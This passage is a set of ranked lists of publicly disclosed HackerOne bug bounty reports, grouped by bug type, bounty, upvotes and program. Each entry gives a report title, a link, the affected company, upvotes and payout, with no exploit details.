7. [Mozilla VPN Clients: RCE via file write and path traversal](https://hackerone.com/reports/2995025) to Mozilla - 166 upvotes, $6000
8. [XSS Reflected on reddit.com via url path](https://hackerone.com/reports/1051373) to Reddit - 155 upvotes, $0
9. [Path traversal, SSTI and RCE on a MailRu acquisition ](https://hackerone.com/reports/536130) to Mail.ru - 152 upvotes, $2000
10. [[portswigger.net] Path Traversal al /cms/audioitems](https://hackerone.com/reports/2424815) to PortSwigger Web Security - 143 upvotes, $0
11. [Path traversal, to RCE](https://hackerone.com/reports/733072) to GitLab - 140 upvotes, $12000
12. [Directory Traversal in uftpd 2.6-2.10](https://hackerone.com/reports/694141) to ██████ - 136 upvotes, $0
13. [Unauthenticated LFI revealing log information](https://hackerone.com/reports/272578) to Slack - 122 upvotes, $0
14. [Wordpress unzip_file path traversal](https://hackerone.com/reports/205481) to WordPress - 118 upvotes, $0
15. [Path Traversal Vulnerability in Lila Project](ht...

---
### Source: tops_by_bug_type

Top Web Cache reports from HackerOne:

1. [DoS on PayPal via web cache poisoning](https://hackerone.com/reports/622122) to PayPal - 848 upvotes, $9700
2. [Web cache poisoning attack leads to user information and more](https://hackerone.com/reports/492841) to Postmates - 343 upvotes, $500
3. [Web Cache Poisoning leads to Stored XSS ](https://hackerone.com/reports/1424094) to Glassdoor - 133 upvotes, $0
4. [Defacement of catalog.data.gov via web cache poisoning to stored DOMXSS](https://hackerone.com/reports/303730) to GSA Bounty - 91 upvotes, $750
5. [https://themes.shopify.com::: Host header web cache poisoning lead to DoS](https://hackerone.com/reports/1096609) to Shopify - 81 upvotes, $2900
6. [Web Cache Poisoning leads to XSS and DoS](https://hackerone.com/reports/1621540) to Glassdoor - 71 upvotes, $0
7. [web cache deception in https://tradus.com lead to name/user_id enumeration and other info](https://hackerone.com/reports/537564) to OLX - 63 upvotes, $0
8. [Web Cache Deception](https://hackerone.com/reports/2265400) to Glassdoor - 62 upvotes, $0
9. [[https://www.glassdoor.com] -  Web Cache Deception Leads to gdtoken Disclosure ](https://hackerone.com/reports/1343086) to Glassdoor - 60 upvotes, $0
10. [CSRF-tokens on pages without no-cache headers, resulting in ATO when using CloudFlare proxy (Web Cache Deception)](https://hackerone.com/reports/260697) to Discourse - 56 upvotes, $0
11. [Web Cache Deception Attack (XSS)](https://hackerone.com/reports/394016) to Discourse - 49 upvotes, $256
12. [Shopify.com Web Cache Deception vulnerability leads to personal information and CSRF tokens leakage](https://hackerone.com/reports/1271944) to Shopify - 47 upvotes, $800
13. [Web cache deception attack on https://open.vanillaforums.com/messages/all](https://hackerone.com/reports/593712) to Vanilla - 47 upvotes, $150
14. [Web Cache Deception vulnerability on algolia.com leads to personal information leakage](https://hackerone.com/reports/1530066) to Algolia - 46 upvotes, $...

---
### Source: tops_by_bug_type

Top Account Takeover reports from HackerOne:

1. [Account takeover via leaked session cookie](https://hackerone.com/reports/745324) to HackerOne - 1620 upvotes, $20000
2. [Account Takeover via Password Reset without user interactions](https://hackerone.com/reports/2293343) to GitLab - 901 upvotes, $35000
3. [Mass account takeovers using HTTP Request Smuggling on https://slackb.com/ to steal session cookies](https://hackerone.com/reports/737140) to Slack - 864 upvotes, $0
4. [Bypassing Digits origin validation which leads to account takeover](https://hackerone.com/reports/129873) to X / xAI - 614 upvotes, $0
5. [Request smuggling on admin-official.line.me could lead to account takeover](https://hackerone.com/reports/740037) to LY Corporation - 563 upvotes, $0
6. [Flickr Account Takeover using AWS Cognito API](https://hackerone.com/reports/1342088) to Flickr - 436 upvotes, $0
7. [Full account takeover](https://hackerone.com/reports/314808) to Reverb.com - 409 upvotes, $0
8. [Account Takeover worki.ru](https://hackerone.com/reports/744662) to Mail.ru - 391 upvotes, $1700
9. [CVE-2019-5765: 1-click HackerOne account takeover on all Android devices](https://hackerone.com/reports/563870) to Chrome - 375 upvotes, $0
10. [[CSRF] TikTok Careers Portal Account Takeover](https://hackerone.com/reports/1010522) to TikTok - 365 upvotes, $0
11. [Account TakeOver at my.33slona.ru](https://hackerone.com/reports/773519) to Mail.ru - 359 upvotes, $1700
12. [[cs.money] Open Redirect Leads to Account Takeover](https://hackerone.com/reports/905607) to CS Money - 355 upvotes, $0
13. [yelp.com XSS ATO (via login keylogger, link Google account)](https://hackerone.com/reports/2010530) to Yelp - 321 upvotes, $0
14. [Change any Uber user's password through /rt/users/passwordless-signup - Account Takeover (critical)](https://hackerone.com/reports/143717) to Uber - 308 upvotes, $0
15. [Account takeover through the combination of cookie manipulation and XSS](https://hackerone.com/reports/534450) ...

---
### Source: tops_by_bug_type

Top Authentication reports from HackerOne:

1. [Potential pre-auth RCE on Twitter VPN](https://hackerone.com/reports/591295) to X / xAI - 1234 upvotes, $20160
2. [Improper Authentication - any user can login as other user with otp/logout & otp/login](https://hackerone.com/reports/921780) to Snapchat - 962 upvotes, $0
3. [Subdomain Takeover to Authentication bypass ](https://hackerone.com/reports/335330) to Roblox - 776 upvotes, $0
4. [[ RCE ] Through stopping the redirect in /admin/* the attacker able to bypass Authentication And Upload Malicious File](https://hackerone.com/reports/683957) to Mail.ru - 340 upvotes, $0
5. [Shopify admin authentication bypass using partners.shopify.com](https://hackerone.com/reports/270981) to Shopify - 308 upvotes, $0
6. [Bypass Password Authentication for updating email and phone number - Security Vulnerability](https://hackerone.com/reports/770504) to X / xAI - 285 upvotes, $0
7. [Misuse of an authentication cookie combined with a path traversal on app.starbucks.com permitted access to restricted data](https://hackerone.com/reports/876295) to Starbucks - 236 upvotes, $0
8. [Spring Actuator endpoints publicly available and broken authentication](https://hackerone.com/reports/838635) to LY Corporation - 232 upvotes, $12500
9. [1 Click Account Takeover via Auth Token Theft on marketing.hostinger.com](https://hackerone.com/reports/3081691) to hostinger  - 207 upvotes, $0
10. [Through blocking the redirect in /* the attacker able to bypass Authentication To see Sensitive Data sush as Game Keys , Emails ,..](https://hackerone.com/reports/736273) to Razer - 196 upvotes, $1000
11. [Authentication bypass on auth.uber.com via subdomain takeover of saostatic.uber.com](https://hackerone.com/reports/219205) to Uber - 181 upvotes, $0
12. [Authentication bypass on gist.github.com through SSH Certificates](https://hackerone.com/reports/1901040) to GitHub - 176 upvotes, $10000
13. [Account Takeover via Authentication Bypass in TikTok Account Recove...

---
### Source: tops_by_bug_type

Top Mobile reports from HackerOne:

1. [CVE-2019-5765: 1-click HackerOne account takeover on all Android devices](https://hackerone.com/reports/563870) to Chrome - 375 upvotes, $0
2. [Multiple bugs leads to RCE on TikTok for Android](https://hackerone.com/reports/1065500) to TikTok - 370 upvotes, $0
3. [AWS bucket leading to iOS test build code and configuration exposure](https://hackerone.com/reports/404822) to Slack - 321 upvotes, $1500
4. [[Razer Pay  Mobile App] Broken access control allowing other user's bank account to be deleted](https://hackerone.com/reports/757095) to Razer - 311 upvotes, $1000
5. [Golden techniques to bypass host validations in Android apps](https://hackerone.com/reports/431002) to ██████ - 278 upvotes, $0
6. [Periscope android app deeplink leads to CSRF in follow action](https://hackerone.com/reports/583987) to X / xAI - 223 upvotes, $1540
7. [read new emails from any inbox IOS APP in notification center](https://hackerone.com/reports/977212) to Mail.ru - 186 upvotes, $10000
8. [url that twitter mobile site can not load](https://hackerone.com/reports/500686) to X / xAI - 141 upvotes, $1120
9. [XSS via message subject - mobile application](https://hackerone.com/reports/368912) to Mail.ru - 139 upvotes, $1000
10. [Changing email address on Twitter for Android unsets "Protect your Tweets"](https://hackerone.com/reports/472013) to X / xAI - 118 upvotes, $2940
11. [Possible to steal any protected files on Android](https://hackerone.com/reports/377107) to ownCloud - 114 upvotes, $750
12. [Disclosure of all uploads to Cloudinary via hardcoded api secret in Android app](https://hackerone.com/reports/351555) to Reverb.com - 92 upvotes, $0
13. [Bypass of biometrics security functionality is possible in Android application (com.shopify.mobile)](https://hackerone.com/reports/637194) to Shopify - 88 upvotes, $500
14. [Ability to Add and Verify Uncontrolled Mobile Numbers Leading to Account Takeover (ATO)](https://hackerone.com/reports/2762462) to MTN ...

---
### Source: tops_by_bug_type

Top OpenID reports from HackerOne:

1. [Email Confirmation Bypass in myshop.myshopify.com that Leads to Full Privilege Escalation to Any Shop Owner by Taking Advantage of the Shopify SSO](https://hackerone.com/reports/791775) to Shopify - 1907 upvotes, $0
2. [Able to Takeover Merchants Accounts Even They Have Already Setup SSO, After Bypassing the Email Confirmation](https://hackerone.com/reports/796956) to Shopify - 308 upvotes, $0
3. [Ability to DOS any organization's SSO and open up the door to account takeovers](https://hackerone.com/reports/976603) to Superhuman (formerly Grammarly) - 251 upvotes, $10500
4. [Stealing SSO Login Tokens (snappublisher.snapchat.com)](https://hackerone.com/reports/265943) to Snapchat - 241 upvotes, $7500
5. [HackerOne SAML signup domain enforcement bypass results in unauthorized access to HackerOne PullRequest organization](https://hackerone.com/reports/2101076) to HackerOne - 224 upvotes, $0
6. [SAML Signature verification bypass allows logging into any user (with specific conditions)](https://hackerone.com/reports/2579939) to GitHub - 192 upvotes, $0
7. [Insecure Zendesk SSO implementation by generating JWT client-side](https://hackerone.com/reports/638635) to Trint Ltd - 100 upvotes, $0
8. [SAML Authentication Bypass on uchat.uberinternal.com](https://hackerone.com/reports/223014) to Uber - 87 upvotes, $8500
9. [Twitter SSO allows unverified e-mail registration, leads to Slack and social media hijacks](https://hackerone.com/reports/235139) to Zendesk - 70 upvotes, $0
10. [ID4me feature of OpenID connect app available even when disabled ](https://hackerone.com/reports/2376929) to Nextcloud - 65 upvotes, $0
11. [[auth2.zomato.com] Reflected XSS at `oauth2/fallbacks/error` | ORY Hydra an OAuth 2.0 and OpenID Connect Provider](https://hackerone.com/reports/456333) to Eternal - 50 upvotes, $0
12. [(HackerOne SSO-SAML) Login CSRF, Open Redirect, and Self-XSS Possible Exploitation](https://hackerone.com/reports/171398) to HackerOne - 43...

---
### Source: tops_by_bug_type

Top DoS reports from HackerOne:

1. [DoS on PayPal via web cache poisoning](https://hackerone.com/reports/622122) to PayPal - 848 upvotes, $9700
2. [profile-picture name parameter with large value lead to DoS for other users and programs on the platform](https://hackerone.com/reports/764434) to HackerOne - 474 upvotes, $0
3. [Denial of service to WP-JSON API by cache poisoning the CORS allow origin header](https://hackerone.com/reports/591302) to Automattic - 405 upvotes, $0
4. [DoS Vulnerability via Cache Poisoning on cdn.shopify.com and shopify-assets.shopifycdn.com](https://hackerone.com/reports/1695604) to Shopify - 254 upvotes, $3800
5. [Denial of service via cache poisoning](https://hackerone.com/reports/409370) to HackerOne - 252 upvotes, $2500
6. [Ability to DOS any organization's SSO and open up the door to account takeovers](https://hackerone.com/reports/976603) to Superhuman (formerly Grammarly) - 251 upvotes, $10500
7. [Uploading large payload on domain instructions causes server-side DoS](https://hackerone.com/reports/887321) to HackerOne - 205 upvotes, $2500
8. [xmlrpc.php FILE IS enable it will used for Bruteforce attack and Denial of Service(DoS)](https://hackerone.com/reports/752073) to Nord Security - 162 upvotes, $0
9. [Node disk DOS by writing to container /etc/hosts](https://hackerone.com/reports/867699) to Kubernetes - 161 upvotes, $1000
10. [DoS on the Issue page by exploiting Mermaid.](https://hackerone.com/reports/470067) to GitLab - 144 upvotes, $3000
11. [character limitation bypass can lead to DoS on Twitter App and 500 Internal Server Error](https://hackerone.com/reports/819088) to X / xAI - 140 upvotes, $0
12. [a very long name in hey.com can prevent anyone from accessing their contacts and probably can cause denial of service](https://hackerone.com/reports/1018037) to Basecamp - 131 upvotes, $1000
13. [Permanent DoS with one click.](https://hackerone.com/reports/975827) to Automattic - 127 upvotes, $0
14. [DOS of RSKJ server](https://h...

---
### Source: tops_by_bug_type

Top Subdomain Takeover reports from HackerOne:

1. [Subdomain Takeover to Authentication bypass ](https://hackerone.com/reports/335330) to Roblox - 776 upvotes, $0
2. [Subdomain takeover of datacafe-cert.starbucks.com](https://hackerone.com/reports/665398) to Starbucks - 310 upvotes, $0
3. [Authentication bypass on auth.uber.com via subdomain takeover of saostatic.uber.com](https://hackerone.com/reports/219205) to Uber - 181 upvotes, $0
4. [Subdomain takeover of storybook.lystit.com](https://hackerone.com/reports/779442) to Lyst - 162 upvotes, $1000
5. [Hacker.One Subdomain Takeover](https://hackerone.com/reports/159156) to HackerOne - 154 upvotes, $0
6. [ Subdomain Takeover Via Insecure CloudFront Distribution cdn.grab.com](https://hackerone.com/reports/352869) to Grab - 140 upvotes, $1000
7. [Subdomain takeover at info.hacker.one](https://hackerone.com/reports/202767) to HackerOne - 134 upvotes, $0
8. [Multiple Subdomain Takeovers: fly.staging.shipt.com, fly.us-west-2.staging.shipt.com, fly.us-east-1.staging.shipt.com](https://hackerone.com/reports/576857) to Shipt - 128 upvotes, $0
9. [Subdomain takeover of mydailydev.starbucks.com](https://hackerone.com/reports/570651) to Starbucks - 122 upvotes, $0
10. [Subdomain takeover of d02-1-ag.productioncontroller.starbucks.com](https://hackerone.com/reports/661751) to Starbucks - 122 upvotes, $0
11. [Subdomain takeover on http://fastly.sc-cdn.net/](https://hackerone.com/reports/154425) to Snapchat - 113 upvotes, $3000
12. [Subdomain takeover on svcgatewayus.starbucks.com](https://hackerone.com/reports/325336) to Starbucks - 109 upvotes, $0
13. [Subdomain takeover on happymondays.starbucks.com due to non-used AWS S3 DNS record](https://hackerone.com/reports/186766) to Starbucks - 105 upvotes, $0
14. [Subdomain takeover on usclsapipma.cv.ford.com](https://hackerone.com/reports/484420) to Ford - 104 upvotes, $0
15. [Subdomain takeover of fr1.vpn.zomans.com](https://hackerone.com/reports/1182864) to Eternal - 96 upvotes, $3...

---
### Source: tops_by_bug_type

Top XSS reports from HackerOne:

1. [Bypass for #488147 enables stored XSS on https://paypal.com/signin again](https://hackerone.com/reports/510152) to PayPal - 2671 upvotes, $20000
2. [Reflected XSS on https://www.glassdoor.com/employers/sem-dual-lp/](https://hackerone.com/reports/846338) to Glassdoor - 684 upvotes, $0
3. [Stored XSS on https://paypal.com/signin via cache poisoning](https://hackerone.com/reports/488147) to PayPal - 682 upvotes, $18900
4. [Stored XSS in Wiki pages](https://hackerone.com/reports/526325) to GitLab - 619 upvotes, $0
5. [Stored XSS on imgur profile](https://hackerone.com/reports/484434) to Imgur - 608 upvotes, $0
6. [One-click account hijack for anyone using Apple sign-in with Reddit, due to response-type switch + leaking href to XSS on www.redditmedia.com](https://hackerone.com/reports/1567186) to Reddit - 503 upvotes, $0
7. [XSS in steam react chat client](https://hackerone.com/reports/409850) to Valve - 487 upvotes, $7500
8. [Reflected XSS in OAUTH2 login flow ](https://hackerone.com/reports/697099) to LY Corporation - 485 upvotes, $1989
9. [Cross-Site-Scripting on www.tiktok.com and m.tiktok.com leading to Data Exfiltration](https://hackerone.com/reports/968082) to TikTok - 467 upvotes, $0
10. [XSS vulnerable parameter in a location hash](https://hackerone.com/reports/146336) to Slack - 452 upvotes, $0
11. [Blind XSS on image upload](https://hackerone.com/reports/1010466) to CS Money - 444 upvotes, $1000
12. [Panorama UI XSS leads to Remote Code Execution via Kick/Disconnect Message](https://hackerone.com/reports/631956) to Valve - 417 upvotes, $0
13. [Stored XSS Vulnerability](https://hackerone.com/reports/643908) to WordPress - 402 upvotes, $0
14. [[accounts.reddit.com] Redirect parameter allows for XSS](https://hackerone.com/reports/1962645) to Reddit - 391 upvotes, $5000
15. [Reflected XSS on www.hackerone.com and resources.hackerone.com](https://hackerone.com/reports/840759) to HackerOne - 385 upvotes, $500
16. [Reflected XSS a...

---
### Source: tops_by_bug_type

Top Open Redirect reports from HackerOne:

1. [[cs.money] Open Redirect Leads to Account Takeover](https://hackerone.com/reports/905607) to CS Money - 355 upvotes, $0
2. [XSS and Open Redirect on MoPub Login](https://hackerone.com/reports/683298) to X / xAI - 247 upvotes, $1540
3. [Open Redirect in secure.showmax.com](https://hackerone.com/reports/749338) to Showmax - 225 upvotes, $550
4. [Open redirect at https://inventory.upserve.com/http://google.com/](https://hackerone.com/reports/469803) to Upserve  - 177 upvotes, $1200
5. [Open Redirect in Logout & Login](https://hackerone.com/reports/1788006) to Expedia Group Bug Bounty - 168 upvotes, $1000
6. [Open redirect due to scanning QR code via brave browser](https://hackerone.com/reports/1946534) to Brave Software - 145 upvotes, $0
7. [Open Redirect on central.uber.com allows for account takeover](https://hackerone.com/reports/206591) to Uber - 141 upvotes, $0
8. [Open redirect](https://hackerone.com/reports/2957962) to XVIDEOS - 137 upvotes, $0
9. [CRLF to XSS & Open Redirection](https://hackerone.com/reports/2012519) to TikTok - 95 upvotes, $0
10. [Twitter lite(Android): Vulnerable to local file steal, Javascript injection, Open redirect ](https://hackerone.com/reports/499348) to X / xAI - 93 upvotes, $0
11. [Open redirect vulnerability](https://hackerone.com/reports/380760) to Rockstar Games - 83 upvotes, $250
12. [Open redirect](https://hackerone.com/reports/753399) to Nord Security - 81 upvotes, $0
13. [Open Redirect on ███████](https://hackerone.com/reports/2265413) to Fastly VDP - 74 upvotes, $0
14. [Open Redirect](https://hackerone.com/reports/1213580) to Affirm - 73 upvotes, $250
15. [[dev.twitter.com] XSS and Open Redirect](https://hackerone.com/reports/260744) to X / xAI - 72 upvotes, $1120
16. [open redirected by host header](https://hackerone.com/reports/2828499) to Localize - 72 upvotes, $0
17. [Open Redirect](https://hackerone.com/reports/504751) to Omise - 71 upvotes, $100
18. [Chained open redirects ...

---
### Source: tops_by_bug_type

Top Information Disclosure reports from HackerOne:

1. [Sensitive user information disclosure at bonjour.uber.com/marketplace/_rpc via the 'userUuid' parameter](https://hackerone.com/reports/542340) to Uber - 641 upvotes, $0
2. [[Grab Android/iOS] Insecure deeplink leads to sensitive information disclosure](https://hackerone.com/reports/401793) to Grab - 543 upvotes, $0
3. [Web cache poisoning attack leads to user information and more](https://hackerone.com/reports/492841) to Postmates - 343 upvotes, $500
4. [Information Disclosure in /skills call](https://hackerone.com/reports/188719) to HackerOne - 283 upvotes, $10000
5. [sdrc.starbucks.com - Information Disclosure via unsecured attachment directory](https://hackerone.com/reports/769016) to Starbucks - 197 upvotes, $0
6. [Unauthenticated access to sensitive user information](https://hackerone.com/reports/702677) to Razer - 184 upvotes, $500
7. [Information Disclosure through Sentry Instance ███████](https://hackerone.com/reports/697512) to Eternal - 176 upvotes, $750
8. [[IDOR] API endpoint leaking sensitive user information](https://hackerone.com/reports/723118) to Razer - 172 upvotes, $375
9. [Information disclosure with sensitive data](https://hackerone.com/reports/703600) to Mail.ru - 156 upvotes, $1500
10. [Information disclosure via a misconfigured third-party product](https://hackerone.com/reports/739251) to Algolia - 155 upvotes, $0
11. [information disclosure of secret_key_base via encoding charcters](https://hackerone.com/reports/460545) to GitLab - 145 upvotes, $3500
12. [[c-api.city-mobil.ru] Client authentication bypass leads to information disclosure](https://hackerone.com/reports/772118) to Mail.ru - 143 upvotes, $0
13. [[Information Disclosure] Amazon S3 Bucket of Shopify Ping (iOS) have public access of other users image](https://hackerone.com/reports/1021906) to Shopify - 133 upvotes, $2900
14. [IDOR at mtnmobad.mtnbusiness.com.ng leads to PII leakage. ](https://hackerone.com/reports/1773609) to ...

---
### Source: tops_100

Top 100 paid reports from HackerOne:

1. [Github access token exposure](https://hackerone.com/reports/1087489) to Shopify - $50000, 1498 upvotes
2. [[Pre-Submission][H1-4420-2019] API access to Phabricator on code.uberinternal.com from leaked certificate in git repo](https://hackerone.com/reports/591813) to Uber - $39999, 429 upvotes
3. [Account Takeover via Password Reset without user interactions](https://hackerone.com/reports/2293343) to GitLab - $35000, 901 upvotes
4. [Незащищённый экземпляр Zeppelin ](https://hackerone.com/reports/992564) to Mail.ru - $35000, 169 upvotes
5. [Remote Command Execution via Github import](https://hackerone.com/reports/1679624) to GitLab - $33510, 378 upvotes
6. [RCE via the DecompressedArchiveSizeValidator and Project BulkImports (behind feature flag)](https://hackerone.com/reports/1609965) to GitLab - $33510, 367 upvotes
7. [RCE via npm misconfig -- installing internal libraries from the public registry](https://hackerone.com/reports/925585) to PayPal - $30000, 927 upvotes
8. [Arbitrary file read  via the bulk imports UploadsPipeline](https://hackerone.com/reports/1439593) to GitLab - $29000, 321 upvotes
9. [Exposed Kubernetes API - RCE/Exposed Creds](https://hackerone.com/reports/455645) to Snapchat - $25000, 1181 upvotes
10. [The /reports/:id.json endpoint discloses potentially sensitive user attributes when reporter summary is present](https://hackerone.com/reports/3000510) to HackerOne - $25000, 612 upvotes
11. [SQL Injection in report_xml.php through countryFilter[] parameter](https://hackerone.com/reports/383127) to Valve - $25000, 398 upvotes
12. [Disclosing  PolicyPageAssetGroup in Private Programs via /graphql `gid://hackerone/PolicyPageAssetGroupsIndex::PolicyPageAssetGroup/{id}`](https://hackerone.com/reports/1618347) to HackerOne - $25000, 275 upvotes
13. [RepositoryPipeline allows importing of local git repos](https://hackerone.com/reports/1685822) to GitLab - $22300, 81 upvotes
14. [access list owner can escalate his...

---
### Source: tops_100

Top 100 upvoted reports from HackerOne:

1. [Takeover an account that doesn't have a Shopify ID and more](https://hackerone.com/reports/867513) to Shopify - 2982 upvotes, $0
2. [Bypass for #488147 enables stored XSS on https://paypal.com/signin again](https://hackerone.com/reports/510152) to PayPal - 2671 upvotes, $20000
3. [Email Confirmation Bypass in myshop.myshopify.com that Leads to Full Privilege Escalation to Any Shop Owner by Taking Advantage of the Shopify SSO](https://hackerone.com/reports/791775) to Shopify - 1907 upvotes, $0
4. [Account takeover via leaked session cookie](https://hackerone.com/reports/745324) to HackerOne - 1620 upvotes, $20000
5. [Github access token exposure](https://hackerone.com/reports/1087489) to Shopify - 1498 upvotes, $50000
6. [Arbitrary file read via the UploadsRewriter when moving and issue](https://hackerone.com/reports/827052) to GitLab - 1495 upvotes, $20000
7. [Token leak in security challenge flow allows retrieving victim's PayPal email and plain text password](https://hackerone.com/reports/739737) to PayPal - 1402 upvotes, $15300
8. [RCE on Steam Client via buffer overflow in Server Info](https://hackerone.com/reports/470520) to Valve - 1287 upvotes, $0
9. [Potential pre-auth RCE on Twitter VPN](https://hackerone.com/reports/591295) to X / xAI - 1234 upvotes, $20160
10. [Exposed Kubernetes API - RCE/Exposed Creds](https://hackerone.com/reports/455645) to Snapchat - 1181 upvotes, $25000
11. [Confidential data of users and limited metadata of programs and reports accessible via GraphQL](https://hackerone.com/reports/489146) to HackerOne - 1028 upvotes, $0
12. [Improper Authentication - any user can login as other user with otp/logout & otp/login](https://hackerone.com/reports/921780) to Snapchat - 962 upvotes, $0
13. [RCE via npm misconfig -- installing internal libraries from the public registry](https://hackerone.com/reports/925585) to PayPal - 927 upvotes, $30000
14. [Account Takeover via Password Reset without user int...

---
### Source: tops_by_program

Top reports from TikTok program at HackerOne:

1. [Cross-Site-Scripting on www.tiktok.com and m.tiktok.com leading to Data Exfiltration](https://hackerone.com/reports/968082) to TikTok - 467 upvotes, $0
2. [Multiple bugs leads to RCE on TikTok for Android](https://hackerone.com/reports/1065500) to TikTok - 370 upvotes, $0
3. [[CSRF] TikTok Careers Portal Account Takeover](https://hackerone.com/reports/1010522) to TikTok - 365 upvotes, $0
4. [Reflected XSS in TikTok endpoints](https://hackerone.com/reports/1350887) to TikTok - 355 upvotes, $0
5. [RCE on TikTok Ads Portal](https://hackerone.com/reports/1024575) to TikTok - 309 upvotes, $0
6. [Stored-XSS-ads.tiktok.com](https://hackerone.com/reports/2306491) to TikTok - 309 upvotes, $0
7. [Incorrect authorization to the intelbot service leading to ticket information](https://hackerone.com/reports/1328546) to TikTok - 216 upvotes, $15000
8. [IDOR delete any Tickets on ads.tiktok.com](https://hackerone.com/reports/1475520) to TikTok - 214 upvotes, $0
9. [Stored XSS on TikTok Ads](https://hackerone.com/reports/1504202) to TikTok - 200 upvotes, $2500
10. [Blocked user can see live video](https://hackerone.com/reports/1067967) to TikTok - 197 upvotes, $418
11. [Reflected XSS on Pangle Endpoint ](https://hackerone.com/reports/2352968) to TikTok - 192 upvotes, $5000
12. [TikTok 2FA Bypass](https://hackerone.com/reports/1247108) to TikTok - 189 upvotes, $1564
13. [Account Takeover via Authentication Bypass in TikTok Account Recovery](https://hackerone.com/reports/2443228) to TikTok - 164 upvotes, $12000
14. [Unauthorized Access to TikTok Account [Private Videos] via API Endpoint](https://hackerone.com/reports/2868084) to TikTok - 161 upvotes, $0
15. [External SSRF and Local File Read via video upload due to vulnerable FFmpeg HLS processing](https://hackerone.com/reports/1062888) to TikTok - 155 upvotes, $2727
16. [HTML Injection on TikTok Ads](https://hackerone.com/reports/2299529) to TikTok - 152 upvotes, $250
17. [DOM XSS in...

---
### Source: tops_by_program

[Back](../README.md)

Top reports from Razer program at HackerOne:

1. [🐞 OS Command Injection at https://sea-web.gold.razer.com/lab/ws-lookup via IP parameter](https://hackerone.com/reports/821962) to Razer - 676 upvotes, $2000
2. [🐞 OS Command Injection at https://sea-web.gold.razer.com/lab/ws-lookup via IP parameter](https://hackerone.com/reports/821962) to Razer - 676 upvotes, $2000
3. [SQL injection at https://sea-web.gold.razer.com/ajax-get-status.php via txid parameter](https://hackerone.com/reports/819738) to Razer - 580 upvotes, $2000
4. [SQL Injection in https://api-my.pay.razer.com/inviteFriend/getInviteHistoryLog](https://hackerone.com/reports/811111) to Razer - 528 upvotes, $2000
5. [OTP token bypass in accessing user settings](https://hackerone.com/reports/699082) to Razer - 339 upvotes, $1000
6. [[Razer Pay  Mobile App] Broken access control allowing other user's bank account to be deleted](https://hackerone.com/reports/757095) to Razer - 311 upvotes, $1000
7. [[Razer Pay  Mobile App] Broken access control allowing other user's bank account to be deleted](https://hackerone.com/reports/757095) to Razer - 311 upvotes, $1000
8. [Reflected XSS at https://pay.gold.razer.com escalated to account takeover](https://hackerone.com/reports/723060) to Razer - 287 upvotes, $750
9. [SQL Injection at https://sea-web.gold.razer.com/lab/cash-card-incomplete-translog-resend via period-hour Parameter](https://hackerone.com/reports/781205) to Razer - 240 upvotes, $2000
10. [[api.easy2pay.co]  SQL Injection at fortumo via TransID parameter [Bypassing Signature Validation🔥]](https://hackerone.com/reports/894325) to Razer - 232 upvotes, $4000
11. [[api.easy2pay.co]  SQL Injection at fortumo via TransID parameter [Bypassing Signature Validation🔥]](https://hackerone.com/reports/894325) to Razer - 232 upvotes, $4000
12. [Admin Management - Login Using Default Password - Leads to Image Upload Backdoor/Shell](https://hackerone.com/reports/699030) to Razer - 199 upvotes, $200
13....

---
### Source: tops_by_program

Top reports from ownCloud program at HackerOne:

1. [Possible to steal any protected files on Android](https://hackerone.com/reports/377107) to ownCloud - 114 upvotes, $750
2. [Cross-Site Request Forgery ](https://hackerone.com/reports/2041007) to ownCloud - 110 upvotes, $0
3. [Authentication Bypass with usage of PreSignedURL](https://hackerone.com/reports/2337427) to ownCloud - 40 upvotes, $2000
4. [Federated share permissions can be increased by recipient](https://hackerone.com/reports/1990443) to ownCloud - 29 upvotes, $500
5. [Banner Grabbing - Apache Server Version Disclousure](https://hackerone.com/reports/269467) to ownCloud - 19 upvotes, $0
6. [Arbitrary Code Injection in ownCloud’s Windows Client](https://hackerone.com/reports/155657) to ownCloud - 16 upvotes, $0
7. [Remote Code Execution through Deserialization Attack in OwnBackup app.](https://hackerone.com/reports/562335) to ownCloud - 16 upvotes, $0
8. [GitHub Security Lab (GHSL) Vulnerability Report: Insufficient path validation in ReceiveExternalFilesActivity.java (GHSL-2022-060)](https://hackerone.com/reports/1650270) to ownCloud - 14 upvotes, $50
9. [Remote Code Execution through "Files_antivirus" plugin](https://hackerone.com/reports/903872) to ownCloud - 14 upvotes, $0
10. [GitHub Security Lab (GHSL) Vulnerability Report: SQLInjection in FileContentProvider.kt (GHSL-2022-059)](https://hackerone.com/reports/1650264) to ownCloud - 12 upvotes, $300
11. [Theft of protected files on Android](https://hackerone.com/reports/1454002) to ownCloud - 11 upvotes, $50
12. [Protocol Smuggling over LDAP password field](https://hackerone.com/reports/1054282) to ownCloud - 11 upvotes, $0
13. [RCE in ci.owncloud.com / ci.owncloud.org](https://hackerone.com/reports/98559) to ownCloud - 10 upvotes, $0
14. [SMB User Authentication Bypass and Persistence](https://hackerone.com/reports/148151) to ownCloud - 10 upvotes, $0
15. [User Information Disclosure via REST API](https://hackerone.com/reports/197786) to ownCloud - 1...

---
### Source: tops_by_program

Top reports from Paragon Initiative Enterprises program at HackerOne:

1. [BAD Code ! ](https://hackerone.com/reports/180074) to Paragon Initiative Enterprises - 483 upvotes, $0
2. [DMARC  Not found for paragonie.com   URGENT](https://hackerone.com/reports/179828) to Paragon Initiative Enterprises - 136 upvotes, $0
3. [Subdomain Takeover](https://hackerone.com/reports/180393) to Paragon Initiative Enterprises - 67 upvotes, $0
4. [I am because bug](https://hackerone.com/reports/226094) to Paragon Initiative Enterprises - 38 upvotes, $0
5. [ssl info shown ](https://hackerone.com/reports/149369) to Paragon Initiative Enterprises - 31 upvotes, $0
6. [[Critical] billion dollars issue](https://hackerone.com/reports/244836) to Paragon Initiative Enterprises - 29 upvotes, $0
7. [Stored Cross-Site-Scripting in CMS Airship's  authors profiles](https://hackerone.com/reports/148741) to Paragon Initiative Enterprises - 23 upvotes, $50
8. [Email Spoof](https://hackerone.com/reports/115452) to Paragon Initiative Enterprises - 16 upvotes, $0
9. [Site support SNI But Browser can't](https://hackerone.com/reports/149442) to Paragon Initiative Enterprises - 15 upvotes, $0
10. [Content-type sniffing leads to stored XSS in CMS Airship on Internet Explorer ](https://hackerone.com/reports/151231) to Paragon Initiative Enterprises - 15 upvotes, $0
11. [Spf ](https://hackerone.com/reports/116927) to Paragon Initiative Enterprises - 14 upvotes, $0
12. [Stored XSS using  SVG ](https://hackerone.com/reports/148853) to Paragon Initiative Enterprises - 12 upvotes, $50
13. [Paragonie Airship Admin CSRF on Extensions Pages](https://hackerone.com/reports/243094) to Paragon Initiative Enterprises - 11 upvotes, $100
14. [Full directory path listing](https://hackerone.com/reports/230098) to Paragon Initiative Enterprises - 10 upvotes, $0
